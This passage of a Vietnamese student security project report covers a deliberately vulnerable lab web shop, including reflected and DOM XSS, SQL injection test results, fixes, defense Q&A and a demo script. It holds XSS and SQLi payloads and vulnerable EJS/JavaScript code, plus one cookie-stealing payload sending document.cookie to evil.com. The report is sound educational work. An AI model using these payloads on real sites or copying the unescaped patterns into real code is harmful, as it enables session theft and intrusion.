## 4.5 Kịch Bản 5: Reflected XSS — Trang Tìm Kiếm

### 4.5.1 Mô tả lỗ hổng

Trang tìm kiếm hiển thị lại từ khóa người dùng nhập vào ("Kết quả tìm kiếm cho: X") mà không HTML-encode, sử dụng `<%- q %>` thay vì `<%= q %>`.

### 4.5.2 Code dễ bị lỗi

```html
<!-- Template search.ejs - ❌ -->
<p>Kết quả tìm kiếm cho: <strong>"<%- q %>"</strong></p>
<!-- Nếu q = <script>alert(1)</script> → script được thực thi! -->
```

### 4.5.3 Payload khai thác

**URL tấn công:**
```
http://localhost:3000/search?q=<script>alert('Reflected XSS!')</script>
```

**Payload lấy cookie:**
```
http://localhost:3000/search?q=<script>document.location='http://evil.com?c='+document.cookie</script>
```

**Cách phát tán:** Kẻ tấn công gửi link trên (đã encode) đến nạn nhân qua email/chat. Khi nạn nhân click, script thực thi trên trình duyệt của họ.

### 4.5.4 Biện pháp khắc phục

```html
<!-- Template search.ejs - ✅ -->
<p>Kết quả tìm kiếm cho: <strong>"<%= q %>"</strong></p>
<!-- EJS encode: < → &lt; > → &gt; → Script hiển thị như text bình thường -->
```

---

## 4.6 Kịch Bản 6: DOM-based XSS — URL Hash Fragment

### 4.6.1 Mô tả lỗ hổng

Trang `/welcome` đọc giá trị từ `location.hash` (phần sau dấu `#` trong URL) và ghi vào `innerHTML` mà không sanitize. Lỗ hổng này xảy ra **hoàn toàn ở phía client**, server không xử lý payload.

### 4.6.2 Code dễ bị lỗi

```javascript
// ❌ VULNERABLE JavaScript (dom-xss.ejs)
window.addEventListener('DOMContentLoaded', function() {
    const name = decodeURIComponent(location.hash.substring(1));
    
    // innerHTML + dữ liệu từ URL = DOM XSS!
    document.getElementById('welcome-msg').innerHTML = 'Xin chào, ' + name + '!';
});
```

### 4.6.3 Payload khai thác

```
URL: http://localhost:3000/welcome#<img src=x onerror=alert('DOM XSS!')>
URL: http://localhost:3000/welcome#<svg onload=alert(document.cookie)>
URL: http://localhost:3000/welcome#<iframe src="javascript:alert(1)">
```

**Tại sao đặc biệt nguy hiểm:**
- Payload nằm trong `#fragment`, **không gửi lên server** → Server log, WAF không thể thấy!
- Chỉ tồn tại trong JavaScript phía client

### 4.6.4 Biện pháp khắc phục

```javascript
// ✅ SECURE: Dùng textContent thay vì innerHTML
window.addEventListener('DOMContentLoaded', function() {
    const name = decodeURIComponent(location.hash.substring(1));
    
    // textContent tự động escape HTML → không thực thi script
    document.getElementById('welcome-msg').textContent = 'Xin chào, ' + (name || 'Khách') + '!';
});

// ✅ Hoặc: DOMPurify (sanitize library)
const cleanName = DOMPurify.sanitize(name);
document.getElementById('welcome-msg').innerHTML = 'Xin chào, ' + cleanName + '!';
```

## 4.7 Đánh Giá Kết Quả Kiểm Thử (Before / After)

Để tổng hợp kết quả của quá trình khai thác thực nghiệm và vá lỗ hổng, dưới đây là bảng so sánh trực quan hành vi của ứng dụng ở hai trạng thái: trước khi vá (Vulnerable App) và sau khi vá (Secure App).

| Mã kiểm thử | Lỗ hổng | Payload | Vulnerable App (Port 3000) | Secure App (Port 3001) |
|---|---|---|---|---|
| **SQLI-01** | Login bypass | `admin'--` | Đăng nhập trái phép thành công | Từ chối đăng nhập |
| **SQLI-02** | UNION SQLi | Search UNION payload | Lộ dữ liệu seed nhạy cảm (users) | Không ảnh hưởng (xử lý như chuỗi thường) |
| **XSS-01** | Stored XSS | `<script>alert(1)</script>` | Script tự động thực thi | Hiển thị dạng văn bản thuần |
| **XSS-02** | Reflected XSS | Query string payload | Script tự động thực thi | Hiển thị dạng văn bản thuần |
| **XSS-03** | DOM XSS | URL hash payload | Script tự động thực thi | Hiển thị dạng văn bản thuần |

---

# Chương 5: Kết Luận và Hướng Phát Triển

## 5.1 Kết Quả Đạt Được

Qua quá trình thực hiện đồ án, nhóm đã hoàn thành các mục tiêu đề ra:

**Về lý thuyết:**
- Hiểu rõ bản chất, nguyên nhân và phân loại của SQL Injection và XSS
- Nắm được vị trí của các lỗ hổng này trong OWASP Top 10 và mức độ nguy hiểm thực tế

**Về thực hành:**
- Xây dựng thành công ứng dụng TMĐT ShopVN với đầy đủ chức năng thực tế
- Cài cắm và demo thành công 6 lỗ hổng bảo mật (3 SQLi + 3 XSS) trong môi trường lab
- Triển khai đầy đủ các biện pháp khắc phục trong phiên bản Secure
- So sánh trực quan hành vi trước/sau khi vá lỗi

**Về nhận thức:**
- Nhận ra rằng **một dòng code sai** (nối chuỗi thay vì prepared statement, hay `<%-` thay vì `<%=`) có thể dẫn đến hậu quả nghiêm trọng
- Hiểu tại sao "Defense in Depth" — nhiều lớp bảo vệ — quan trọng hơn là tin vào một biện pháp duy nhất

## 5.2 Bài Học Kinh Nghiệm

1. **Bảo mật phải được nghĩ từ đầu** (Security by Design), không phải vá sau khi phát hiện lỗi
2. **Prepared Statement** là biện pháp đơn giản nhất và hiệu quả nhất chống SQL Injection — không có lý do gì để không dùng
3. **Output Encoding** là nguyên tắc vàng trong phòng chống XSS — dữ liệu từ người dùng PHẢI được encode trước khi hiển thị
4. **HTTPOnly cookie** là một cải tiến đơn giản nhưng quan trọng — giảm đáng kể nguy cơ từ XSS
5. **CSP** là lớp bảo vệ thứ hai hiệu quả — ngay cả khi XSS xảy ra, CSP có thể ngăn script thực thi

## 5.3 Hướng Phát Triển

Đồ án này có thể được mở rộng theo các hướng sau:

1. **Mở rộng phạm vi lỗ hổng:** CSRF, IDOR (Insecure Direct Object Reference), Path Traversal, File Upload
2. **Tích hợp công cụ tự động:** Hướng dẫn sử dụng OWASP ZAP Scanner hoặc sqlmap trong môi trường lab
3. **Thêm lớp bảo vệ nâng cao:** Rate limiting, 2FA, CAPTCHA chống brute force
4. **Xây dựng hệ thống monitoring:** Ghi log tấn công, cảnh báo realtime khi phát hiện payload
5. **Containerization nâng cao:** Kubernetes deployment, network isolation giữa các service
6. **Mở rộng sang framework khác:** Phân tích tương tự trên Spring Boot (Java) hoặc Laravel (PHP)

---

# Bảng So Sánh Trước/Sau Khi Vá

| # | Lỗ hổng | Vị trí | Nguyên nhân | Hậu quả | Payload Lab | Biện pháp khắc phục | Trạng thái |
|---|---|---|---|---|---|---|---|
| 1 | SQL Injection | POST /login | Nối chuỗi SQL | Bypass auth, chiếm tài khoản admin | `admin'--` | Prepared Statement, Input Validation | ✅ Đã vá |
| 2 | SQL Injection | GET /search | LIKE với input thô | Lấy toàn bộ bảng users | `%' UNION SELECT...--` | Prepared Statement (`?` placeholder) | ✅ Đã vá |
| 3 | SQL Injection | GET /product/:id | ID không validate | UNION lấy dữ liệu nhạy cảm | `/product/0 UNION SELECT...` | `isInt().toInt()` + Prepared Statement | ✅ Đã vá |
| 4 | Stored XSS | POST /comment (render) | `<%- %>` unescaped | Script chạy với MỌI người dùng xem trang | `<script>alert(1)</script>` | `<%= %>` + `.escape()` + xss library | ✅ Đã vá |
| 5 | Reflected XSS | GET /search?q= | `<%- q %>` trong template | Script chạy trên browser nạn nhân qua link | `?q=<script>alert(1)</script>` | Đổi sang `<%= q %>` | ✅ Đã vá |
| 6 | DOM XSS | GET /welcome#fragment | `innerHTML` với hash | Script chạy, WAF không phát hiện | `#<img src=x onerror=alert(1)>` | `textContent` thay vì `innerHTML` | ✅ Đã vá |
| — | Mật khẩu plain-text | DB users | Không hash | DB bị lộ → tất cả mật khẩu bị lộ | — | bcrypt hash | ✅ Đã vá |
| — | Cookie thiếu bảo mật | Tất cả | Thiếu flags | XSS đánh cắp cookie dễ dàng | — | httpOnly + SameSite (Bật Secure trên HTTPS production) | ✅ Đã vá |

---

# Câu Hỏi Phản Biện và Đáp Án

## Q1: Tại sao SQL Injection nguy hiểm hơn các lỗ hổng khác?

**Đáp án:**
SQL Injection nguy hiểm vì nó cho phép kẻ tấn công **tương tác trực tiếp với cơ sở dữ liệu** — lớp dữ liệu quan trọng nhất của hệ thống. Hậu quả có thể bao gồm:
- Đọc toàn bộ dữ liệu người dùng (tên, mật khẩu, địa chỉ, thẻ tín dụng)
- Sửa/xóa dữ liệu (UPDATE/DELETE không được ủy quyền)
- Bypass xác thực → chiếm tài khoản bất kỳ kể cả admin
- Trong một số cấu hình, có thể thực thi lệnh hệ điều hành

---

## Q2: Prepared Statement ngăn SQL Injection như thế nào?

**Đáp án:**
Prepared Statement tách biệt **cấu trúc câu truy vấn** và **dữ liệu đầu vào** thành hai bước riêng biệt:
1. **Compile phase:** Database phân tích cú pháp câu query với `?` placeholder — cấu trúc SQL đã được xác định
2. **Execute phase:** Dữ liệu người dùng được gửi riêng, database xử lý nó như **dữ liệu thuần túy** (không phải câu lệnh SQL)

Dù kẻ tấn công gửi `admin'--`, database hiểu đây là chuỗi ký tự tìm kiếm, không phải lệnh SQL. Các ký tự đặc biệt (`'`, `--`, `;`) đều bị escape tự động.

---

## Q3: XSS khác SQL Injection ở điểm nào?

**Đáp án:**

| | SQL Injection | XSS |
|---|---|---|
| **Mục tiêu tấn công** | Máy chủ / Database | Người dùng / Trình duyệt |
| **Khai thác** | Thao túng câu truy vấn SQL | Chèn JavaScript vào trang web |
| **Hậu quả chính** | Rò rỉ/sửa database | Đánh cắp session, phishing |
| **Nơi xảy ra** | Server-side | Client-side |
| **Phòng chống chính** | Prepared Statement | Output Encoding |

---

## Q4: Stored XSS nguy hiểm hơn Reflected XSS ở đâu?

**Đáp án:**
- **Reflected XSS:** Payload tồn tại trong URL → kẻ tấn công cần **lừa từng nạn nhân** click vào link độc. Nếu người dùng cẩn thận (không click link lạ), tấn công thất bại. Server cũng có thể phát hiện trong access log.
- **Stored XSS:** Payload được **lưu vĩnh viễn trong database** → tự động tấn công MỌI người xem trang đó, kể cả admin, không cần bất kỳ hành động nào từ kẻ tấn công sau khi đã inject. Nguy hiểm hơn nhiều vì: tự lan rộng, tấn công cả admin (→ leo thang đặc quyền), khó phát hiện hơn.

---

## Q5: Tại sao không chỉ validate input mà còn phải encode output?

**Đáp án:**
Đây là nguyên tắc **Defense in Depth (phòng thủ nhiều lớp)**:

- **Validate input** (đầu vào): Từ chối dữ liệu không hợp lệ — nhưng không thể chặn 100% vì một số ký tự đặc biệt có thể hợp lệ trong một context (ví dụ: ký tự `<` hợp lệ trong tên `O'Brien` hay toán học `3 < 5`)
- **Encode output** (đầu ra): **Quan trọng hơn** — dù dữ liệu gì vào database, khi hiển thị ra HTML đều được encode → XSS không thể xảy ra kể cả khi dữ liệu xấu đã lọt vào DB

Chỉ validate mà không encode: Nếu ai đó tìm cách bypass validation, XSS vẫn xảy ra.
Có encode output: Dù có bypass validation, dữ liệu khi render đều an toàn.

---

## Q6: CSP có thay thế được việc sanitize dữ liệu không?

**Đáp án:**
**Không.** CSP là lớp bảo vệ bổ sung, không phải thay thế cho sanitize. Lý do:
- CSP không ngăn dữ liệu xấu vào database
- CSP chỉ kiểm soát những gì trình duyệt được phép thực thi — nhưng một số browser cũ không hỗ trợ CSP đầy đủ
- Nếu CSP bị cấu hình sai (`unsafe-inline`), sẽ không hiệu quả
- CSP không ngăn được tất cả dạng XSS (ví dụ: dựa vào domain đã whitelist)

**Kết luận:** Nên dùng cả hai: sanitize dữ liệu VÀ thiết lập CSP → Defense in Depth.

---

## Q7: Nếu dùng ORM thì còn bị SQL Injection không?

**Đáp án:**
**Phụ thuộc vào cách sử dụng ORM:**

- **ORM đúng cách** (dùng query builder có sẵn): **Rất ít nguy cơ** — Sequelize, Hibernate, Prisma tự tham số hóa query
  ```javascript
  // Sequelize - An toàn
  User.findAll({ where: { username: userInput } });
  ```
- **ORM sai cách** (raw query với nối chuỗi): **Vẫn có thể bị SQLi!**
  ```javascript
  // Sequelize raw query - Nguy hiểm!
  sequelize.query(`SELECT * FROM users WHERE username = '${input}'`);
  ```

**Kết luận:** ORM giúp giảm nguy cơ SQLi, nhưng không loại trừ hoàn toàn nếu dùng raw query sai cách.

---

## Q8: Làm sao kiểm thử lại sau khi vá lỗi?

**Đáp án:**
Quy trình kiểm thử hồi quy (Regression Testing) sau khi vá:

1. **Kiểm thử thủ công:** Nhập lại tất cả các payload đã dùng để khai thác → xác nhận chúng không còn hiệu quả
2. **Kiểm tra đầu vào bình thường:** Đảm bảo hệ thống vẫn hoạt động đúng với dữ liệu hợp lệ (không bị false positive)
3. **Kiểm thử tự động:** Dùng OWASP ZAP hoặc Burp Suite Scanner để quét lại
4. **Review code:** Đảm bảo không còn pattern `<%- %>` cho dữ liệu user, không còn nối chuỗi SQL
5. **Kiểm tra CSP header:** Dùng browser DevTools → Network → xem Response Headers
6. **Kiểm tra cookie flags:** DevTools → Application → Cookies → xác nhận `HttpOnly`, `SameSite`

---

# Kịch Bản Demo Bảo Vệ

## Thời gian: 10-15 phút

### Phần 1: Giới thiệu ứng dụng (2 phút)

*"Thưa thầy/cô, em xin giới thiệu ShopVN — một ứng dụng TMĐT giả lập mà em đã xây dựng cho đồ án này. Ứng dụng có đầy đủ các chức năng của một cửa hàng trực tuyến: đăng nhập, xem sản phẩm, tìm kiếm, đặt hàng, viết bình luận và trang admin."*

- Mở `http://localhost:3000` (phiên bản có lỗi — viền đỏ VULNERABLE)
- Giới thiệu trang chủ, dẫn đến trang sản phẩm, trang login

### Phần 2: Demo SQL Injection — Login (3 phút)

*"Em sẽ demo lỗ hổng số 1: SQL Injection tại form đăng nhập."*

1. Mở trang `http://localhost:3000/login`
2. **Demo bình thường:** Nhập sai tài khoản → hiện "Sai tài khoản hoặc mật khẩu"
3. **Demo payload:** Nhập `admin'--` vào username, bất kỳ gì vào password → Enter
4. Kết quả: **Đăng nhập thành công với quyền Admin!**
5. Mở console server: chỉ ra câu query bị inject
6. Giải thích: `'--` đã comment hóa điều kiện password

*"Như thầy/cô thấy, chỉ cần một ký tự đặc biệt `'--`, kẻ tấn công đã vào được tài khoản admin mà không cần biết mật khẩu."*

### Phần 3: Demo cách vá SQL Injection (2 phút)

1. Mở `http://localhost:3001/login` (phiên bản đã vá — viền xanh SECURE)
2. Nhập lại payload `admin'--` → Enter
3. Kết quả: **Đăng nhập thất bại** — "Sai tài khoản hoặc mật khẩu"
4. Mở `app-secure/app.js` → chỉ ra dòng `db.query('... WHERE username = ?', [username])`

*"Chỉ cần thay từ nối chuỗi sang prepared statement, lỗ hổng đã được loại bỏ hoàn toàn."*

### Phần 4: Demo XSS — Bình luận sản phẩm (4 phút)

1. Quay lại `http://localhost:3000` (phiên bản có lỗi)
2. Vào trang bất kỳ sản phẩm
3. Cuộn xuống form bình luận
4. Nhập vào ô bình luận: `<script>alert('Stored XSS - Em đã hack ShopVN!')</script>`
5. Submit → **Alert popup xuất hiện ngay lập tức!**
6. Reload trang → **Alert lại xuất hiện** (vì đã lưu trong DB)
7. Mở một tab khác (giả sử người dùng khác) → Alert cũng xuất hiện

*"Đây là Stored XSS — payload đã lưu vào database và tấn công MỌI người xem trang này, kể cả admin."*

**Demo cách vá:**
1. Chuyển sang `http://localhost:3001` (phiên bản đã vá)
2. Nhập cùng payload → Submit
3. Kết quả: Bình luận hiển thị như văn bản thường: `<script>alert(...)` — không thực thi!
4. Chỉ ra trong code: `<%= comment.content %>` thay vì `<%- comment.content %>`

### Phần 5: Tổng kết bài học (2 phút)

*"Qua đồ án này, em rút ra 3 bài học chính:*

*1. **Một dòng code sai có thể gây thảm họa** — Nối chuỗi SQL hay dùng `<%-` thay vì `<%=` là những lỗi nhỏ nhưng hậu quả cực kỳ nghiêm trọng.*

*2. **Biện pháp khắc phục rất đơn giản** — Prepared Statement và Output Encoding không khó implement nhưng hiệu quả 100%.*

*3. **Bảo mật phải được nghĩ từ đầu** — Vá lỗi sau khi deploy tốn kém hơn rất nhiều so với viết code an toàn ngay từ đầu.*

*Em xin cảm ơn thầy/cô!"*

---

# Gợi Ý Ảnh Chụp Minh Họa (18 Ảnh Chính)

Để báo cáo được súc tích, tránh loãng và tập trung vào những nội dung quan trọng nhất, sinh viên nên ưu tiên đưa 18 ảnh minh họa cốt lõi sau vào nội dung chính của báo cáo. Các ảnh chi tiết khác có thể tham khảo tại tài liệu nội bộ [SCREENSHOT_CHECKLIST.md](file:///d:/Coding/CyberSecurity/ceh-web-lab/docs/SCREENSHOT_CHECKLIST.md).

| STT | Tên hình ảnh | Nội dung minh họa | Vị trí / Cách chụp |
|---|---|---|---|
| 1 | Kiến trúc Lab / Docker | Danh sách các container đang chạy thể hiện mô hình Docker Lab | Terminal: `docker-compose ps` |
| 2 | Giao diện Vulnerable App | Trang chủ ShopVN Vulnerable (màu đỏ chủ đạo, banner cảnh báo) | `http://localhost:3000` |
| 3 | Giao diện Secure App | Trang chủ ShopVN Secure (màu xanh lá chủ đạo, banner an toàn) | `http://localhost:3001` |
| 4 | SQLi Login trước vá | Đăng nhập thành công bằng payload `admin'--` | `http://localhost:3000/login` |
| 5 | SQLi Login sau vá | Đăng nhập thất bại (báo lỗi sai tài khoản) với cùng payload | `http://localhost:3001/login` |
| 6 | SQLi Search trước vá | Kết quả search bị UNION SQLi dẫn đến rò rỉ dữ liệu bảng users | `http://localhost:3000/search?q=...` |
| 7 | SQLi Search sau vá | Kết quả search an toàn, không hiển thị dữ liệu rò rỉ | `http://localhost:3001/search?q=...` |
| 8 | Stored XSS trước vá | Alert popup xuất hiện khi mở trang chi tiết sản phẩm chứa bình luận độc hại | `http://localhost:3000/product/1` |
| 9 | Stored XSS sau vá | Bình luận độc hại hiển thị dạng text an toàn (các thẻ script bị mã hóa) | `http://localhost:3001/product/1` |
| 10 | Reflected XSS trước vá | Alert popup xuất hiện từ tham số tìm kiếm chứa script | `http://localhost:3000/search?q=<script>...` |
| 11 | Reflected XSS sau vá | Tham số chứa script được render dạng text an toàn trong kết quả tìm kiếm | `http://localhost:3001/search?q=<script>...` |
| 12 | DOM XSS trước vá | Alert popup xuất hiện từ URL Hash Fragment tại trang chào mừng | `http://localhost:3000/welcome#<img...>` |
| 13 | DOM XSS sau vá | Dữ liệu URL Hash hiển thị dạng text thuần an toàn | `http://localhost:3001/welcome#<img...>` |
| 14 | Code SQL nối chuỗi | Đoạn code query sử dụng string concatenation dễ bị tấn công | `app-vulnerable/app.js` |
| 15 | Code Prepared Statement | Đoạn code query sử dụng `?` placeholder để tham số hóa an toàn | `app-secure/app.js` |
| 16 | Code `<%- %>` lỗi | Đoạn code EJS template render dữ liệu không escape gây XSS | `app-vulnerable/views/product.ejs` |
| 17 | Code `<%= %>` đã vá | Đoạn code EJS template sử dụng tag escape tự động để chặn XSS | `app-secure/views/product.ejs` |
| 18 | Security Headers & Cookies | Response Headers chứa CSP và cookie session có flag HttpOnly, SameSite | F12 DevTools Network & Application |

*— Hết báo cáo —*

**Tài liệu tham khảo:**
1. OWASP. (2021). *OWASP Top Ten*. https://owasp.org/Top10/
2. OWASP. (2021). *OWASP Testing Guide v4.2*. https://owasp.org/www-project-web-security-testing-guide/
3. PortSwigger. (2024). *Web Security Academy — SQL Injection*. https://portswigger.net/web-security/sql-injection
4. PortSwigger. (2024). *Web Security Academy — Cross-Site Scripting*. https://portswigger.net/web-security/cross-site-scripting
5. NIST. (2024). *CWE-89: SQL Injection*. https://cwe.mitre.org/data/definitions/89.html
6. NIST. (2024). *CWE-79: Cross-site Scripting*. https://cwe.mitre.org/data/definitions/79.html
7. Stuttard, D., & Pinto, M. (2011). *The Web Application Hacker's Handbook*. Wiley.
